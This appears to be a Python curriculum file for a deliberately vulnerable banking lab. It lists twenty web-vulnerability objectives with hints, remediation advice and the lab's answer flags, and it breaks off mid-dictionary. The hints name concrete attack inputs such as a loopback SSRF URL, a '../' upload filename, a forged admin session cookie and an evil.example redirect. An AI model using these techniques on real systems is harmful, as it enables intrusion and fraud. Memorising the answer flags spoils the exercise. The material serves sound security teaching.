"""
Curriculum catalog and instructor solutions for ROCK BANK LAB (20 objectives).

SECURITY BOUNDARY:
- `OBJECTIVES` contains ONLY student-safe learning material (no exact flags or exploit answers).
- `FLAGS` and `INSTRUCTOR_SOLUTIONS` are kept separate and must ONLY be accessed by
  server-side flag verification or `@instructor_required` routes.
"""

CATEGORIES = [
    "Injection & Parsing",
    "Access Control & Authentication",
    "Client-Side & Redirects",
    "Server-Side & File Handling",
    "API, Business Logic & Concurrency",
]

FLAGS = {
    "sql_injection":                "FLAG{r0ck_sqli_auth_bypass_91a}",
    "idor":                         "FLAG{r0ck_idor_account_view_2b4}",
    "broken_access_control":        "FLAG{r0ck_missing_authz_check_7c1}",
    "privilege_escalation":         "FLAG{r0ck_onboard_role_trust_d93}",
    "stored_xss":                   "FLAG{r0ck_stored_xss_ticket_55e}",
    "reflected_xss":                "FLAG{r0ck_reflected_xss_search_f12}",
    "csrf":                         "FLAG{r0ck_csrf_transfer_no_token_6a8}",
    "ssrf":                         "FLAG{r0ck_ssrf_credit_bureau_3d7}",
    "path_traversal":               "FLAG{r0ck_path_traversal_statement_c40}",
    "weak_auth":                    "FLAG{r0ck_unsalted_md5_hashes_9e2}",
    "session_mgmt":                 "FLAG{r0ck_forgeable_session_b61}",
    "jwt_weakness":                 "FLAG{r0ck_jwt_weak_secret_alg_none_1f8}",
    "mass_assignment":              "FLAG{r0ck_mass_assign_premium_77d}",
    "insecure_upload":              "FLAG{r0ck_upload_traversal_dispute_a05}",
    "race_condition":               "FLAG{r0ck_race_cashback_double_9b3}",
    "rate_limiting":                "FLAG{r0ck_no_throttle_brute_force_e61}",
    "open_redirect":                "FLAG{r0ck_open_redirect_next_param_44c}",
    "xxe":                          "FLAG{r0ck_xxe_statement_import_7aa}",
    "insecure_deserialization":     "FLAG{r0ck_pickle_notif_prefs_rce_2d9}",
    "business_logic_info_exposure": "FLAG{r0ck_negative_transfer_and_backup_leak_5f0}",
}

OBJECTIVES = [
    {
        "id": 1,
        "slug": "sql_injection",
        "title": "SQL Injection Authentication Bypass",
        "category": "Injection & Parsing",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "POST /login",
        "what_it_means": "SQL Injection occurs when untrusted user input is concatenated directly into a database query rather than separated as bound parameters, allowing an attacker to alter the query's logic.",
        "why_it_happens": "The authentication handler builds its SQL SELECT statement using raw string formatting on the username field instead of parameterized placeholders.",
        "how_to_identify": "Test login inputs with SQL syntax characters such as single quotes and comment delimiters, and inspect how authentication behavior or error handling changes.",
        "lab_instructions": [
            "Open the ROCK Bank Sign-In page (/login).",
            "Examine how the username and password form submits credentials.",
            "Craft a username input that terminates the SQL string literal and comments out the password check.",
            "After bypassing authentication, inspect the Set-Cookie headers or browser cookies for an audit flag cookie.",
        ],
        "learning_objectives": [
            "Understand how string-concatenated SQL breaks query boundaries.",
            "Explain why parameterized queries prevent SQL injection.",
        ],
        "hints": [
            "Focus on the username field on /login rather than the password field.",
            "When SQL injection bypasses the password check, inspect the cookies set on the login redirect (look for x_audit_note).",
        ],
        "expected_evidence": "FLAG{...} recorded in the x_audit_note cookie upon bypassed login.",
        "remediation": "Always use parameterized queries (prepared statements with ? placeholders in SQLite) and never interpolate user input into SQL strings.",
        "concepts": ["OWASP A03:2021 Injection", "CWE-89", "Prepared Statements"],
    },
    {
        "id": 2,
        "slug": "idor",
        "title": "Insecure Direct Object Reference (IDOR)",
        "category": "Access Control & Authentication",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "GET /accounts/<account_id>",
        "what_it_means": "IDOR happens when an application exposes direct database identifiers (like numeric account IDs) in URLs or parameters and fetches records without verifying that the logged-in user owns them.",
        "why_it_happens": "The account detail route checks that a user is logged in, then queries the accounts table by the URL integer ID without filtering by user_id.",
        "how_to_identify": "Log in as a standard customer, visit your account detail page, and observe numeric identifiers in the URL path.",
        "lab_instructions": [
            "Sign in as customer arjun.mehta (Password@123) and navigate to Accounts.",
            "Open your account detail page and note the numeric ID in the URL.",
            "Request another customer's account ID to verify whether ownership is enforced.",
        ],
        "learning_objectives": [
            "Distinguish authentication (who you are) from authorization (what you own).",
            "Implement server-side ownership checks on object lookups.",
        ],
        "hints": [
            "Look at the URL when viewing your own account from /accounts.",
            "Try adjacent small integer IDs such as 1 or 3 while logged in as arjun.mehta.",
        ],
        "expected_evidence": "FLAG{...} displayed in the compliance note when viewing another user's account.",
        "remediation": "Enforce ownership on every record query (e.g., WHERE id = ? AND user_id = ?) or use non-guessable user-scoped references.",
        "concepts": ["OWASP A01:2021 Broken Access Control", "CWE-639", "Object-Level Authorization"],
    },
    {
        "id": 3,
        "slug": "broken_access_control",
        "title": "Broken Access Control on Admin Endpoint",
        "category": "Access Control & Authentication",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "GET /admin/audit-log",
        "what_it_means": "Broken Access Control occurs when sensitive administrative endpoints fail to enforce role or authentication checks, exposing privileged data to unauthorized visitors.",
        "why_it_happens": "While the primary /admin dashboard validates the user's role, a secondary administrative route was left without any authentication or role guard.",
        "how_to_identify": "Enumerate common administrative sub-paths without an authenticated admin session and compare HTTP status codes.",
        "lab_instructions": [
            "Verify that /admin blocks unauthenticated users with 403 Forbidden.",
            "Probe common administrative sub-routes (such as audit or log endpoints) without admin privileges.",
            "Inspect the exposed audit output for sensitive data and the flag.",
        ],
        "learning_objectives": [
            "Understand why route-level authorization must be centralized rather than ad hoc.",
            "Identify sensitive administrative endpoints left exposed during development.",
        ],
        "hints": [
            "The primary dashboard lives at /admin, which is protected. What sub-paths often sit under /admin/?",
            "Check /admin/audit-log directly in your browser or HTTP client.",
        ],
        "expected_evidence": "FLAG{...} printed at the bottom of the exposed audit log dump.",
        "remediation": "Apply centralized authentication and role-based access control decorators or middleware across all administrative routes by default.",
        "concepts": ["OWASP A01:2021 Broken Access Control", "CWE-862", "Deny-by-Default"],
    },
    {
        "id": 4,
        "slug": "privilege_escalation",
        "title": "Privilege Escalation via Onboarding Form",
        "category": "Access Control & Authentication",
        "difficulty": "Intermediate",
        "points": 150,
        "target_route": "GET/POST /onboard/<token>",
        "what_it_means": "Privilege Escalation allows a user or invitee to obtain higher permissions (such as administrator access) than the server intended to grant.",
        "why_it_happens": "The staff onboarding endpoint trusts a hidden 'role' field submitted in the POST body instead of enforcing the intended_role bound to the invitation token in the database.",
        "how_to_identify": "Inspect hidden HTML form fields on account-creation or onboarding workflows and test whether the server validates them against server-side state.",
        "lab_instructions": [
            "Locate the staff onboarding workflow (/onboard/<token>) using the lab's issued onboarding token (a91f7e2c).",
            "Inspect the HTML source of the onboarding form for hidden role parameters.",
            "Submit the onboarding form with an elevated role value and observe the created account role.",
        ],
        "learning_objectives": [
            "Recognize why hidden HTML form inputs are fully user-controlled.",
            "Bind authorization attributes strictly to server-side token metadata.",
        ],
        "hints": [
            "View page source on /onboard/a91f7e2c and examine the <input type='hidden'> element.",
            "Note that onboarding tokens are single-use; if you already consumed it during testing, reset the bank database with --reset.",
        ],
        "expected_evidence": "FLAG{...} returned on the onboarding confirmation page when role is escalated to admin.",
        "remediation": "Ignore client-supplied role parameters on registration/onboarding; read intended_role exclusively from the server-side token record.",
        "concepts": ["OWASP A01:2021 Broken Access Control", "CWE-269", "Server-Side Trust Boundaries"],
    },
    {
        "id": 5,
        "slug": "stored_xss",
        "title": "Stored Cross-Site Scripting (XSS)",
        "category": "Client-Side & Redirects",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "POST /support -> GET /admin",
        "what_it_means": "Stored XSS occurs when user-supplied input is saved to a database and later rendered in HTML pages without context-aware output encoding, executing scripts in other users' browsers.",
        "why_it_happens": "Support ticket bodies are persisted in SQLite and rendered in both customer support and admin views using Jinja's |safe filter, bypassing autoescaping.",
        "how_to_identify": "Submit benign HTML markup in persistent fields (tickets, profiles, comments) and check whether tags render as raw HTML instead of escaped text.",
        "lab_instructions": [
            "Log in as a customer and open the Support page (/support).",
            "Submit a support ticket containing HTML/JavaScript markup in the message body.",
            "View the ticket as an administrator on /admin (using valid admin login or another objective) to observe cross-session rendering.",
        ],
        "learning_objectives": [
            "Explain why disabling template autoescaping (|safe) introduces Stored XSS.",
            "Understand how Stored XSS impacts higher-privileged viewers such as admins.",
        ],
        "hints": [
            "Submit a ticket on /support with standard script or event-handler markup.",
            "The Stored XSS flag is revealed on /admin once a privileged admin views the unescaped ticket.",
        ],
        "expected_evidence": "Unescaped script execution in the DOM and FLAG{...} displayed in the /admin ticket review panel.",
        "remediation": "Remove |safe on untrusted user data so Jinja2 autoescapes output, and enforce a strict Content-Security-Policy (CSP).",
        "concepts": ["OWASP A03:2021 Injection", "CWE-79", "Output Encoding", "CSP"],
    },
    {
        "id": 6,
        "slug": "reflected_xss",
        "title": "Reflected Cross-Site Scripting (XSS)",
        "category": "Client-Side & Redirects",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "GET /transactions?q=...",
        "what_it_means": "Reflected XSS occurs when an HTTP request parameter is immediately echoed back into the HTML response without sanitization or escaping.",
        "why_it_happens": "The transaction search route wraps the raw query parameter 'q' inside Markup(...) and renders it via |safe to highlight the search term.",
        "how_to_identify": "Pass special HTML characters (<, >, quotes) into search boxes or URL query parameters and inspect the resulting HTML source.",
        "lab_instructions": [
            "Log in as a customer and open Transaction History (/transactions).",
            "Search with HTML angle-bracket markup in the search input.",
            "Inspect both the rendered DOM and the HTML page source around the search summary.",
        ],
        "learning_objectives": [
            "Understand why markupsafe.Markup must never wrap untrusted user strings.",
            "Contrast Reflected XSS with Stored XSS.",
        ],
        "hints": [
            "Try searching for a tag containing angle brackets on /transactions?q=...",
            "View the page source (Ctrl+U / DevTools Elements) around 'Showing results for:' to see an HTML comment.",
        ],
        "expected_evidence": "Unescaped HTML reflected in the search banner and FLAG{...} inside an HTML comment.",
        "remediation": "Pass raw query text to Jinja2 templates without Markup() or |safe so autoescaping neutralizes HTML characters.",
        "concepts": ["OWASP A03:2021 Injection", "CWE-79", "Reflected XSS"],
    },
    {
        "id": 7,
        "slug": "csrf",
        "title": "Cross-Site Request Forgery (CSRF)",
        "category": "Client-Side & Redirects",
        "difficulty": "Intermediate",
        "points": 150,
        "target_route": "POST /transfers",
        "what_it_means": "CSRF forces an authenticated user's browser to execute unwanted state-changing actions (like transferring funds) on a web app where they are logged in, because cookies are attached automatically.",
        "why_it_happens": "The money transfer form does not require or validate an unpredictable per-session anti-CSRF token, and session cookies lack SameSite=Strict/Lax enforcement.",
        "how_to_identify": "Inspect state-changing POST forms for hidden CSRF tokens and test whether requests lacking a matching token or same-origin Referer still succeed.",
        "lab_instructions": [
            "Sign in as arjun.mehta and inspect the Send Money form on /transfers.",
            "Verify whether any anti-CSRF token exists in the form HTML.",
            "Simulate a cross-site POST submission (for example, omitting or altering the Referer header) to transfer funds to another account.",
        ],
        "learning_objectives": [
            "Understand why cookie-based authentication alone does not prove user intent.",
            "Implement synchronizer CSRF tokens and SameSite cookie attributes.",
        ],
        "hints": [
            "Look closely at the form fields in /transfers — only destination account and amount exist.",
            "Submit a POST /transfers request without a same-site Referer header (or from an external HTML page) and inspect the confirmation message.",
        ],
        "expected_evidence": "Transfer completes successfully and FLAG{...} is appended to the confirmation message.",
        "remediation": "Require cryptographically random, per-session CSRF tokens on every state-changing request and configure SameSite=Lax/Strict on session cookies.",
        "concepts": ["OWASP A01:2021", "CWE-352", "Synchronizer Token Pattern", "SameSite Cookies"],
    },
    {
        "id": 8,
        "slug": "ssrf",
        "title": "Server-Side Request Forgery (SSRF)",
        "category": "Server-Side & File Handling",
        "difficulty": "Intermediate",
        "points": 150,
        "target_route": "POST /loans",
        "what_it_means": "SSRF occurs when a server fetches a remote URL provided by a user without restricting destinations, letting attackers probe internal or loopback-only services.",
        "why_it_happens": "The loan eligibility checker calls requests.get(bureau_url) directly on the user-supplied URL with no domain allow-list or IP range blocking.",
        "how_to_identify": "Look for features accepting external URLs (webhooks, feeds, previews, importers) and test whether the server attempts connections to loopback or internal routes.",
        "lab_instructions": [
            "Open the Loans page (/loans) while signed in.",
            "Notice the 'Credit bureau URL' field that asks for a scoring partner URL.",
            "Direct the server-side fetch to an internal-only credit feed endpoint hosted locally on the bank service.",
        ],
        "learning_objectives": [
            "Explain how SSRF turns the web server into a network proxy inside private environments.",
            "Design URL allow-lists and private-IP egress filters.",
        ],
        "hints": [
            "The bank runs an internal endpoint at /internal/credit-feed on localhost.",
            "Supply the full local URL (e.g., http://127.0.0.1:5000/internal/credit-feed) in the Credit bureau URL field.",
        ],
        "expected_evidence": "The internal credit bureau feed contents and FLAG{...} rendered inside the loan eligibility output box.",
        "remediation": "Enforce strict domain allow-lists, block loopback/link-local/RFC1918 IP ranges after DNS resolution, and disable HTTP redirects.",
        "concepts": ["OWASP A10:2021 SSRF", "CWE-918", "Network Segmentation"],
    },
    {
        "id": 9,
        "slug": "path_traversal",
        "title": "Path Traversal in Statement Downloads",
        "category": "Server-Side & File Handling",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "GET /statements/download?file=...",
        "what_it_means": "Path Traversal allows an attacker to read files outside an intended directory by injecting relative path sequences (like ../) into a filename parameter.",
        "why_it_happens": "The download handler concatenates os.path.join('statements', file) without canonicalizing the path or checking that it remains inside STATEMENTS_DIR.",
        "how_to_identify": "Observe query parameters that take filenames (file=, doc=, path=) and test relative parent-directory segments.",
        "lab_instructions": [
            "Open Statements (/statements) and click the January 2026 e-statement link.",
            "Observe the ?file= parameter in /statements/download.",
            "Use relative directory traversal to access the restricted statement archive stored under secrets_store/statement_archive.txt.",
        ],
        "learning_objectives": [
            "Understand why os.path.join() alone does not sandbox user-supplied filenames.",
            "Implement canonical path containment checks using os.path.realpath / commonpath.",
        ],
        "hints": [
            "Statements live inside statements/, one level below the bank root.",
            "Try traversing up one directory into secrets_store/statement_archive.txt.",
        ],
        "expected_evidence": "Contents of statement_archive.txt including FLAG{...} returned as plain text.",
        "remediation": "Map requested filenames via an allow-list ID lookup or validate that os.path.realpath(path) starts inside os.path.realpath(base_dir).",
        "concepts": ["OWASP A01:2021", "CWE-22", "Canonicalization"],
    },
    {
        "id": 10,
        "slug": "weak_auth",
        "title": "Weak Password Hashing & Legacy Exposure",
        "category": "Access Control & Authentication",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "GET /robots.txt -> GET /legacy/users-export",
        "what_it_means": "Weak Authentication covers storing passwords with fast, unsalted cryptographic hashes (such as MD5) and leaking credential material via forgotten endpoints.",
        "why_it_happens": "The application uses bare hashlib.md5() with no salt or work factor, and an unauthenticated legacy CSV export was left online and referenced in robots.txt.",
        "how_to_identify": "Inspect /robots.txt for disallowed paths, check exported hash formats (32 hex chars = MD5), and verify password policies.",
        "lab_instructions": [
            "Inspect /robots.txt on the banking application.",
            "Investigate any disallowed legacy paths revealed there.",
            "Examine the exported password hashes and observe how easily unsalted MD5 digests can be identified or cracked.",
        ],
        "learning_objectives": [
            "Explain why MD5/SHA1 are unsuitable for password storage compared to bcrypt/Argon2.",
            "Understand why robots.txt is public reconnaissance information, not a security control.",
        ],
        "hints": [
            "Visit /robots.txt first.",
            "The disallowed /legacy path hosts /legacy/users-export.",
        ],
        "expected_evidence": "CSV dump of usernames and MD5 hashes containing FLAG{...}.",
        "remediation": "Hash passwords with memory-hard salted algorithms (Argon2id or bcrypt), remove legacy exports, and enforce strong password policies.",
        "concepts": ["OWASP A07:2021 Identification & Auth Failures", "CWE-328", "Salted Slow Hashing"],
    },
    {
        "id": 11,
        "slug": "session_mgmt",
        "title": "Forgeable Unsigned Session Cookies",
        "category": "Access Control & Authentication",
        "difficulty": "Intermediate",
        "points": 150,
        "target_route": "Cookie: session -> GET /admin",
        "what_it_means": "Weak Session Management occurs when session cookies store user identity or role directly in an unsigned, client-editable format rather than an opaque random token or cryptographically signed payload.",
        "why_it_happens": "The bank encodes session cookies simply as Base64('username:role:nonce') and trusts the decoded username and role without verifying an HMAC signature.",
        "how_to_identify": "Decode the session cookie value with Base64 after logging in and test whether modifying the decoded role changes server authorization.",
        "lab_instructions": [
            "Sign in as a regular customer and inspect your 'session' cookie in browser DevTools.",
            "Decode the Base64 value to observe its internal structure.",
            "Construct a forged Base64 session cookie claiming admin identity/role and visit /admin.",
        ],
        "learning_objectives": [
            "Distinguish encoding (Base64) from cryptographic integrity (HMAC / signed tokens).",
            "Understand server-side session storage vs. signed stateless cookies.",
        ],
        "hints": [
            "Decode the 'session' cookie using Base64 — it is colon-separated text.",
            "Replace username and role with admin:admin, re-encode to Base64, set the cookie, and visit /admin.",
        ],
        "expected_evidence": "Access granted to /admin with 'Session audit: FLAG{...}' displayed.",
        "remediation": "Use cryptographically random server-side session IDs or Flask signed cookies with a strong secret, HttpOnly, SameSite, and Secure flags.",
        "concepts": ["OWASP A07:2021", "CWE-565", "Cryptographic Integrity"],
    },
    {
        "id": 12,
        "slug": "jwt_weakness",
        "title": "JWT Weak Secret & 'alg: none' Bypass",
        "category": "API, Business Logic & Concurrency",
        "difficulty": "Advanced",
        "points": 200,
        "target_route": "POST /api/mobile/token -> GET /api/mobile/me",
        "what_it_means": "JWT Vulnerabilities allow attackers to forge tokens by either accepting unsigned tokens ('alg': 'none') or brute-forcing a weak HMAC signing secret.",
        "why_it_happens": "The mobile API endpoint explicitly skips signature verification when header.alg is 'none', and signs HS256 tokens using a short, guessable secret.",
        "how_to_identify": "Obtain a JWT from /api/mobile/token, inspect its decoded header and claims, and test algorithm manipulation or offline secret cracking.",
        "lab_instructions": [
            "Request a mobile JWT via POST /api/mobile/token using a customer account.",
            "Decode the JWT header and payload.",
            "Either forge an unsigned token with alg='none' and role='admin', or crack the weak HS256 secret and re-sign an admin token, then call GET /api/mobile/me.",
        ],
        "learning_objectives": [
            "Explain why 'alg: none' must never be accepted in production JWT validation.",
            "Understand minimum key entropy requirements for HMAC-SHA256 JWTs.",
        ],
        "hints": [
            "Call /api/mobile/token with username=arjun.mehta and password=Password@123.",
            "In /api/mobile/me, sending Authorization: Bearer <token> with role='admin' returns a 'vault' JSON field.",
        ],
        "expected_evidence": "JSON response from /api/mobile/me containing 'vault': 'FLAG{...}'.",
        "remediation": "Reject alg='none', enforce a single explicit algorithm allow-list (e.g., ['HS256']), and use a >=256-bit randomly generated secret.",
        "concepts": ["OWASP A02:2021 Cryptographic Failures", "CWE-347", "JWT Security"],
    },
    {
        "id": 13,
        "slug": "mass_assignment",
        "title": "Mass Assignment of Privilege Fields",
        "category": "API, Business Logic & Concurrency",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "POST /register & POST /profile",
        "what_it_means": "Mass Assignment occurs when a server binds client-supplied parameters directly to internal model attributes (such as premium flags or transaction limits) without field allow-listing.",
        "why_it_happens": "Both /register and /profile include hidden inputs (is_premium, daily_limit) and persist whatever values the client POSTs directly to the users table.",
        "how_to_identify": "Inspect registration and profile-edit forms for hidden fields representing account tier, limits, or privileges.",
        "lab_instructions": [
            "Inspect the HTML source of /register or /profile.",
            "Identify hidden form inputs that control account status or limits.",
            "Tamper with the submitted POST parameter to set is_premium=1, then view /profile.",
        ],
        "learning_objectives": [
            "Understand why UI-hidden fields provide zero server-side enforcement.",
            "Allow-list editable user fields explicitly on every update endpoint.",
        ],
        "hints": [
            "Look at hidden <input> tags on /register and /profile.",
            "Set is_premium=1 when registering or updating your profile, then load /profile.",
        ],
        "expected_evidence": "Profile shows Premium status: Yes along with FLAG{...}.",
        "remediation": "Never accept privilege, tier, or limit columns from user input; only update explicitly allow-listed profile fields.",
        "concepts": ["OWASP A01:2021", "CWE-915", "Input Allow-Listing"],
    },
    {
        "id": 14,
        "slug": "insecure_upload",
        "title": "Insecure File Upload & Filename Path Escape",
        "category": "Server-Side & File Handling",
        "difficulty": "Intermediate",
        "points": 150,
        "target_route": "POST /cards",
        "what_it_means": "Insecure File Upload occurs when an application trusts user-supplied filenames and file types verbatim, enabling arbitrary file writes outside the upload directory or hosting active web content.",
        "why_it_happens": "The card dispute handler passes f.filename directly to os.path.join(UPLOAD_DIR, f.filename) without stripping directory segments, generating safe filenames, or checking extensions.",
        "how_to_identify": "Test uploading non-image extensions and filenames containing relative traversal sequences in the multipart filename header.",
        "lab_instructions": [
            "Sign in and open the Cards page (/cards).",
            "Intercept or craft a multipart/form-data upload for the 'proof' field.",
            "Submit a filename containing parent-directory traversal so the saved destination resolves outside the uploads directory.",
        ],
        "learning_objectives": [
            "Explain why uploaded filenames must be discarded or passed through secure_filename/UUID naming.",
            "Understand risks of serving user uploads from the primary application origin.",
        ],
        "hints": [
            "Standard browsers strip ../ from file inputs; use an HTTP proxy or script to set filename in Content-Disposition.",
            "Use a filename such as ../dispute_escape.txt (avoid overwriting application source files).",
        ],
        "expected_evidence": "Upload confirmation message on /cards containing FLAG{...}.",
        "remediation": "Generate random UUID filenames server-side, validate file magic bytes/extensions against a strict allow-list, and serve uploads from a separate sandboxed domain.",
        "concepts": ["OWASP A04:2021 Insecure Design", "CWE-434", "CWE-22"],
    },
    {
        "id": 15,
        "slug": "race_condition",
        "title": "TOCTOU Race Condition on Cashback",
        "category": "API, Business Logic & Concurrency",
        "difficulty": "Advanced",
        "points": 200,
        "target_route": "POST /redeem-cashback",
        "what_it_means": "A Time-of-Check to Time-of-Use (TOCTOU) race condition happens when concurrent requests pass a pre-check before any request commits its state change, allowing single-use rewards to be redeemed multiple times.",
        "why_it_happens": "The cashback handler checks if 'WELCOME100' was already redeemed, pauses 0.4s before inserting into redeemed and crediting the balance, and uses no database lock or unique constraint.",
        "how_to_identify": "Look for single-use actions (coupons, cashback, withdrawals) and test sending synchronized parallel requests.",
        "lab_instructions": [
            "Sign in as a customer who has not yet claimed the ₹100 welcome cashback (e.g., neha.kapoor or a newly registered user).",
            "Capture the POST /redeem-cashback request and session cookie.",
            "Fire two or more synchronized concurrent POST requests simultaneously so both pass the check before the first commits.",
        ],
        "learning_objectives": [
            "Understand TOCTOU concurrency windows in multi-threaded web servers.",
            "Use atomic SQL transactions and UNIQUE constraints to prevent double-spend bugs.",
        ],
        "hints": [
            "Sequential requests are blocked after the first redemption; requests must overlap within the 0.4s window.",
            "When duplicate redemptions succeed, check the x_audit_note cookie returned on the redirect.",
        ],
        "expected_evidence": "Account balance increases by ₹200+ and x_audit_note cookie contains FLAG{...}.",
        "remediation": "Enforce a database UNIQUE(user_id, code) constraint and perform check-and-insert atomically inside an exclusive transaction.",
        "concepts": ["OWASP A04:2021 Insecure Design", "CWE-362", "Database Atomicity"],
    },
    {
        "id": 16,
        "slug": "rate_limiting",
        "title": "Missing Rate Limiting on Login",
        "category": "Access Control & Authentication",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "POST /login",
        "what_it_means": "Missing Rate Limiting lets automated scripts attempt unlimited login guesses without lockouts, delays, or CAPTCHA challenges.",
        "why_it_happens": "The /login handler logs failed attempts to login_attempts for auditing but never throttles, locks, or delays subsequent requests.",
        "how_to_identify": "Send rapid consecutive failed authentication attempts for a target username and verify responses remain HTTP 200 without 429 Too Many Requests.",
        "lab_instructions": [
            "Select a test username (valid or synthetic).",
            "Send 10 or more failed POST /login attempts within 60 seconds for that same username.",
            "Observe the login error message once the failure threshold is crossed.",
        ],
        "learning_objectives": [
            "Understand why brute-force and credential-stuffing defenses require rate limiting.",
            "Contrast per-account throttling, IP throttling, and exponential backoff.",
        ],
        "hints": [
            "Attempt at least 10 failed logins for the same username within 60 seconds.",
            "Watch the error banner returned below the Sign in button on /login.",
        ],
        "expected_evidence": "Error message on /login appends FLAG{...} after 10+ rapid failures without any throttling.",
        "remediation": "Implement sliding-window rate limits per IP and per account, temporary exponential backoff, and account anomaly alerting.",
        "concepts": ["OWASP A07:2021", "CWE-307", "Brute-Force Mitigation"],
    },
    {
        "id": 17,
        "slug": "open_redirect",
        "title": "Unvalidated Open Redirect on Login",
        "category": "Client-Side & Redirects",
        "difficulty": "Beginner",
        "points": 100,
        "target_route": "POST /login?next=...",
        "what_it_means": "An Open Redirect allows attackers to craft a trusted-domain link that redirects users after login to an arbitrary external phishing site.",
        "why_it_happens": "After successful authentication, /login reads the 'next' query parameter and redirects directly to it without validating that the destination is relative or same-origin.",
        "how_to_identify": "Test login URLs with ?next=https://example.com or protocol-relative //example.com and inspect the 302 Location header.",
        "lab_instructions": [
            "Append ?next=https://example.com to the /login URL.",
            "Sign in with valid customer credentials while intercepting or inspecting HTTP response headers (with redirects disabled or in Network DevTools).",
            "Verify the 302 Location header and audit header.",
        ],
        "learning_objectives": [
            "Understand how open redirects facilitate phishing and OAuth token theft.",
            "Validate redirect targets safely using URL parsing and host allow-lists.",
        ],
        "hints": [
            "Pass ?next=https://evil.example when submitting POST /login.",
            "Inspect the 302 response headers (specifically X-Redirect-Audit) before your browser follows the redirect.",
        ],
        "expected_evidence": "HTTP 302 Location pointing to the external URL and X-Redirect-Audit header containing FLAG{...}.",
        "remediation": "Accept only internal route keys or verify urlparse(next) has empty scheme/netloc and does not start with // or \\.",
        "concepts": ["OWASP A01:2021", "CWE-601", "URL Validation"],
    },
    {
        "id": 18,
        "slug": "xxe",
        "title": "XML External Entity (XXE) Injection",
        "category": "Injection & Parsing",
        "difficulty": "Advanced",
        "points": 200,
        "target_route": "POST /statements/import",
        "what_it_means": "XXE occurs when an XML parser resolves external entity declarations in untrusted XML input, allowing local file disclosure or SSRF.",
        "why_it_happens": "The statement importer initializes lxml.etree.XMLParser(resolve_entities=True, no_network=False), enabling DTD and external SYSTEM entity expansion.",
        "how_to_identify": "Test XML upload/import forms with a harmless custom DOCTYPE internal entity declaration to see if the parser expands entities in the output.",
        "lab_instructions": [
            "Sign in and go to Statements (/statements).",
            "Examine the 'Import a statement from another bank' XML form.",
            "Submit an XML payload defining an external entity pointing to secrets_store/xxe_only.txt (using an appropriate file:// URI or relative path).",
        ],
        "learning_objectives": [
            "Understand how XML DTDs and external SYSTEM entities work.",
            "Learn how to harden XML parsers or use defusedxml.",
        ],
        "hints": [
            "First test an internal entity in <!DOCTYPE ...> to confirm entity expansion is enabled.",
            "The target file is secrets_store/xxe_only.txt relative to the bank application working directory.",
        ],
        "expected_evidence": "Parsed XML output rendered on /statements/import containing FLAG{...}.",
        "remediation": "Disable DTDs and external entity resolution (resolve_entities=False, no_network=True) or use defusedxml.",
        "concepts": ["OWASP A05:2021 Security Misconfiguration", "CWE-611", "XML Hardening"],
    },
    {
        "id": 19,
        "slug": "insecure_deserialization",
        "title": "Insecure Deserialization via Pickle Cookie",
        "category": "Server-Side & File Handling",
        "difficulty": "Advanced",
        "points": 200,
        "target_route": "Cookie: notif_prefs -> GET /notifications",
        "what_it_means": "Insecure Deserialization occurs when untrusted binary object streams (such as Python pickle) are deserialized without signature verification, enabling arbitrary code execution via __reduce__.",
        "why_it_happens": "The /notifications page serializes user preferences into a Base64-encoded pickle cookie and passes client cookies directly to pickle.loads().",
        "how_to_identify": "Save notification preferences, inspect the Base64-decoded 'notif_prefs' cookie for Python pickle opcodes, and test how non-dict objects are handled.",
        "lab_instructions": [
            "Open Notifications (/notifications), save preferences, and inspect the 'notif_prefs' cookie.",
            "Decode the Base64 cookie to recognize Python pickle serialization.",
            "Craft a safe custom object with __reduce__ (e.g., returning a harmless string rather than a dict), Base64-encode it into notif_prefs, and reload /notifications.",
        ],
        "learning_objectives": [
            "Understand why Python pickle must never deserialize untrusted client data.",
            "Replace binary object serialization with signed JSON.",
        ],
        "hints": [
            "Saving preferences on /notifications creates the notif_prefs cookie.",
            "If pickle.loads() returns anything other than a Python dict (for instance via a safe __reduce__ returning a str), the page flags the exploit.",
        ],
        "expected_evidence": "Rendered preference output showing the deserialized object and FLAG{...}.",
        "remediation": "Use JSON for structured client preferences and sign/MAC cookies (or store preferences server-side in SQLite).",
        "concepts": ["OWASP A08:2021 Software & Data Integrity", "CWE-502", "Safe Serialization"],
    },
    {
        "id": 20,
        "slug": "business_logic_info_exposure",
        "title": "Negative Transfer Logic & Info Exposure",
        "category": "API, Business Logic & Concurrency",
        "difficulty": "Intermediate",
        "points": 150,
        "target_route": "POST /transfers or GET /legacy/users-export",
        "what_it_means": "Business Logic flaws arise when application rules fail to enforce domain invariants (such as positive transfer amounts), while Information Exposure leaks sensitive internal data.",
        "why_it_happens": "The transfer endpoint checks balance only when amount > 0, allowing negative amounts to debit the recipient and credit the sender; additionally, the legacy export leaks user hashes.",
        "how_to_identify": "Test boundary and invalid business values (0, negative numbers) in monetary workflows and check legacy endpoints for leaked operational records.",
        "lab_instructions": [
            "Sign in as arjun.mehta and open Send Money (/transfers).",
            "Enter another valid account number (such as XXXX-XXXX-7788) and submit a negative transfer amount.",
            "Observe both the account balance shift and the response confirmation (or inspect /legacy/users-export).",
        ],
        "learning_objectives": [
            "Understand why client-side HTML input constraints do not enforce financial invariants.",
            "Validate strict positive ranges, decimal precision, and authorization on financial transactions.",
        ],
        "hints": [
            "HTML <input type='number'> does not prevent negative numbers from being typed or sent in a POST request.",
            "Send a negative amount like -50 to XXXX-XXXX-7788 on /transfers.",
        ],
        "expected_evidence": "Sender balance increases, recipient balance decreases, and FLAG{...} is shown.",
        "remediation": "Enforce strict server-side domain validation (amount > 0, Decimal arithmetic, daily limits) and remove legacy data exports.",
        "concepts": ["OWASP A04:2021 Insecure Design", "CWE-840", "CWE-200"],
    },
]

LAB_TARGET_PATHS = {
    "sql_injection": "/login",
    "idor": "/accounts/2",
    "broken_access_control": "/admin/audit-log",
    "privilege_escalation": "/onboard/a91f7e2c",
    "stored_xss": "/support",
    "reflected_xss": "/transactions",
    "csrf": "/transfers",
    "ssrf": "/loans",
    "path_traversal": "/statements",
    "weak_auth": "/robots.txt",
    "session_mgmt": "/admin",
    "jwt_weakness": "/dashboard",
    "mass_assignment": "/profile",
    "insecure_upload": "/cards",
    "race_condition": "/dashboard",
